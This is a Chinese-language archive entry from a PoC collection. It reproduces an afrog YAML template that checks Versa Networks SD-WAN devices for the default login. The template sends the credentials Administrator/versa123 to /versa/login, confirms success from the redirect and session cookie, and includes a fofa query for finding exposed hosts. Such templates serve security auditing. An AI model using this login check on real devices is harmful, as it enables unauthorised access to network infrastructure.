---
title: 'versa-default-password: Versa Networks SD-WAN Application Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Versa Networks SD-WAN Application
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/versa-default-password.yaml
biupoc_url: https://poc.biu.life/ti/CCLIcBjp99FljnT8SR2LMViNhUAAe0LOJZwAq-T7jbzL0jAOZDe8eeq8s1gAb0BETBkTI7aUDhC_TtBOIZgSvHsScMlGRBEehFcvZ9q5JWdte5iuQGqr
references:
- https://support.versa-networks.com/support/solutions/articles/23000022646-how-to-change-default-accounts-and-credentials-in-versa-sdwan
- https://support.versa-networks.com/support/solutions/articles/23000010125-changing-default-password-of-versa-director
- https://support.versa-networks.com/support/solutions/articles/23000010329-versa-flexvnf-user-management
- https://layer3life.wordpress.com/2021/10/20/sdwan-versa-building-a-lab-wip/
- https://academy.versa-networks.com/wp-content/uploads/2022/05/Lab-Versa-Director-User-Interface.pdf
- https://docs.versa-networks.com/Secure_SD-WAN/02_Configuration_from_Concerto/Secure_SD-WAN_Configuration/Configure_SD-WAN_User_and_Device_Authentication
---

# versa-default-password: Versa Networks SD-WAN Application Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/CCLIcBjp99FljnT8SR2LMViNhUAAe0LOJZwAq-T7jbzL0jAOZDe8eeq8s1gAb0BETBkTI7aUDhC_TtBOIZgSvHsScMlGRBEehFcvZ9q5JWdte5iuQGqr) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Versa Networks SD-WAN Application
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa "Versa Networks"

## PoC

```yaml
id: versa-default-password

info:
  name: Versa Networks SD-WAN Application Default Login
  author: davidmckennirey
  severity: high
  verified: true
  description: |-
    fofa "Versa Networks"
  tags: versa,default-login
  created: 2023/06/24

rules:
  r0:
    request:
      method: POST
      path: /versa/login
      body: username=Administrator&password=versa123&sso=systemRadio
    expression: |
      response.status == 302 && response.headers["location"].contains("/versa/app/index.html") && response.raw_header.bcontains(b'JSESSIONID=')
expression: r0()
```

独立文件：[`pocs/2025/2025_versa-default-password-versa-networks-sd-wan-application-default-login.yaml`](../../pocs/2025/2025_versa-default-password-versa-networks-sd-wan-application-default-login.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/versa-default-password.yaml
- https://support.versa-networks.com/support/solutions/articles/23000022646-how-to-change-default-accounts-and-credentials-in-versa-sdwan
- https://support.versa-networks.com/support/solutions/articles/23000010125-changing-default-password-of-versa-director
- https://support.versa-networks.com/support/solutions/articles/23000010329-versa-flexvnf-user-management
- https://layer3life.wordpress.com/2021/10/20/sdwan-versa-building-a-lab-wip/
- https://academy.versa-networks.com/wp-content/uploads/2022/05/Lab-Versa-Director-User-Interface.pdf
- https://docs.versa-networks.com/Secure_SD-WAN/02_Configuration_from_Concerto/Secure_SD-WAN_Configuration/Configure_SD-WAN_User_and_Device_Authentication
